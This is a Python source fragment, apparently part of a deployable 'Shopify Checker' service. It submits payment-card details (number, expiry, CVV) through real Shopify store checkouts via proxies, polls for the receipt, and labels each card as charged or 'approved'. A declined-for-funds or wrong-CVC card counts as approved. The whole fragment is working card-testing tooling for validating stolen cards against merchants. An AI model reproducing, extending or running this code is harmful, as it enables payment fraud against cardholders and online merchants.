                    return CheckResult(False, "SubmitSuccess but no receipt ID", gateway, total_price, currency)

                await asyncio.sleep(1)
                for _ in range(5):
                    try:
                        r = await sess.post(
                            gql_url,
                            params={"operationName": "PollForReceipt"},
                            headers=headers,
                            json={"query": QUERY_POLL, "variables": {"receiptId": rid, "sessionToken": sst}},
                        )
                        rec = _nav(r.json(), "data", "receipt")
                    except Exception:
                        await asyncio.sleep(1.5)
                        continue

                    if not isinstance(rec, dict):
                        break

                    rt = _s(rec.get("__typename"))
                    if rt == "ProcessedReceipt":
                        if _s(rec.get("token")):
                            return CheckResult(True, "ORDER_PLACED", gateway, total_price, currency)
                        await asyncio.sleep(1.5)
                        continue
                    elif rt == "FailedReceipt":
                        pe = rec.get("processingError") or {}
                        code = _s(pe.get("code")) if isinstance(pe, dict) else ""
                        if not code and isinstance(pe, dict):
                            code = _s(pe.get("__typename"))
                        return CheckResult(True, _sanitize(_clean_response(code)) if code else "CARD_DECLINED", gateway, total_price, currency)
                    elif rt == "ActionRequiredReceipt":
                        return CheckResult(True, "OTP_REQUIRED", gateway, total_price, currency)
                    elif rt in ("ProcessingReceipt", "WaitingReceipt"):
                        await asyncio.sleep(1.5)
                        continue
                    break

                return CheckResult(True, "MISMATCHED_BILL", gateway, total_price, currency)

            if sub_type == "SubmitFailed":
                return CheckResult(False, _clean_response(_s(sub_data.get("reason"))), gateway, total_price, currency)

            if sub_type == "SubmitRejected":
                errs = sub_data.get("errors") or []
                if errs and isinstance(errs[0], dict):
                    em = errs[0]
                    code = _s(em.get("code"))
                    if code:
                        return CheckResult(False, _sanitize(_clean_response(code)), gateway, total_price, currency)
                    loc = _s(em.get("localizedMessage"))
                    if loc:
                        return CheckResult(False, _sanitize(_clean_response(loc)), gateway, total_price, currency)
                return CheckResult(False, "Submit Rejected", gateway, total_price, currency)

            return CheckResult(False, f"Unhandled submit type: {sub_type}", gateway, total_price, currency)

    except Exception as e:
        return CheckResult(False, f"Flow error: {str(e)}", gateway, total_price, currency)
import os
from fastapi import Request
from fastapi.responses import JSONResponse

API_KEY = os.environ.get("API_KEY", "").strip()
ALLOWED_IPS = [x.strip() for x in os.environ.get("ALLOWED_IPS", "").split(",") if x.strip()]

# ─── FastAPI app ─────────────────────────────────────────────────────────────
app = FastAPI(title="Shopify Checker")

@app.middleware("http")
async def _auth(request: Request, call_next):
    # /health must stay open for Railway's health checks
    if request.url.path == "/health":
        return await call_next(request)

        # Layer 1: API key (accepts header or URL param)
    if API_KEY:
        provided_key = request.headers.get("x-api-key") or request.query_params.get("key")
        if provided_key != API_KEY:
            return JSONResponse({"error": "unauthorized"}, status_code=401)
    # Layer 2: IP allowlist (only fires if ALLOWED_IPS is non-empty)
    if ALLOWED_IPS:
        # Railway passes the real caller IP in x-forwarded-for
        fwd = request.headers.get("x-forwarded-for", "")
        caller_ip = fwd.split(",")[0].strip() if fwd else (request.client.host if request.client else "")
        if caller_ip not in ALLOWED_IPS:
            return JSONResponse({"error": "forbidden"}, status_code=403)

    return await call_next(request)

def _init_sems():
    global _worker_sem
    if _worker_sem is None:
        _worker_sem = asyncio.Semaphore(MAX_WORKERS)
@app.get("/shopify")
@app.get("/")
async def handle_check(request: Request):
    _init_sems()
    try:
        await asyncio.wait_for(_worker_sem.acquire(), timeout=0.001)
    except asyncio.TimeoutError:
        return JSONResponse({"error": "at capacity"}, status_code=503)

    try:
        raw_qs = request.url.query
        cc_raw, proxy_str, site_str = "", "", ""
        for part in raw_qs.split("&"):
            if not part:
                continue
            if part.startswith("proxy="):
                proxy_str = unquote_plus(part[6:])
            elif part.startswith("site="):
                site_str = unquote_plus(part[5:])
            elif not cc_raw:
                decoded = unquote_plus(part).strip()
                if "=" in decoded:
                    _, _, v = decoded.partition("=")
                    if "|" in v:
                        decoded = v
                if "|" in decoded:
                    cc_raw = decoded

        if not cc_raw:
            return JSONResponse({"error": "Missing CC"}, status_code=400)

        if not site_str:
            return JSONResponse({"error": "Missing site"}, status_code=400)

        try:
            parsed = _parse_cc(cc_raw)
        except ValueError as e:
            return JSONResponse({"error": str(e)}, status_code=400)

        # Try up to MAX_RETRIES against the SAME site (no rotation)
        used_site = site_str
        res = CheckResult(False, "NO PRODUCT", price="0.00")
        t0 = time.monotonic()

        for attempt in range(MAX_RETRIES + 1):
            res = await process_card(parsed.cc, parsed.mes, parsed.ano, parsed.cvv, used_site, proxy_str)
            if not _is_retryable(res.response):
                break

        elapsed = f"{time.monotonic() - t0:.1f}s"
        price = res.price if res.price and res.price != "0.00" else "?"

        # --- CLASSIFICATION LOGIC ---
        is_charged = "True" if res.response == "ORDER_PLACED" else "False"

        is_approved = "False"
        approved_keywords = ["INSUFFICIENT_FUNDS", "INCORRECT_CVC", "OTP_REQUIRED", "3DS", "CVV"]

        if res.response == "ORDER_PLACED":
            is_approved = "True"
        elif any(k in res.response.upper() for k in approved_keywords):
            is_approved = "True"

        return JSONResponse({
            "Response": res.response,
            "CC": cc_raw,
            "Site": used_site,
            "Price": f"{price} {res.currency}",
            "Gate": res.gateway,
            "Charged": is_charged,
            "Approved": is_approved,
            "Time": elapsed,
        })
    finally:
        _worker_sem.release()

@app.get("/health")
async def handle_health():
    _init_sems()
    return {
        "status": "ok",
        "workers_cap": MAX_WORKERS,
        "workers_busy": MAX_WORKERS - _worker_sem._value,
    }

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=PORT)
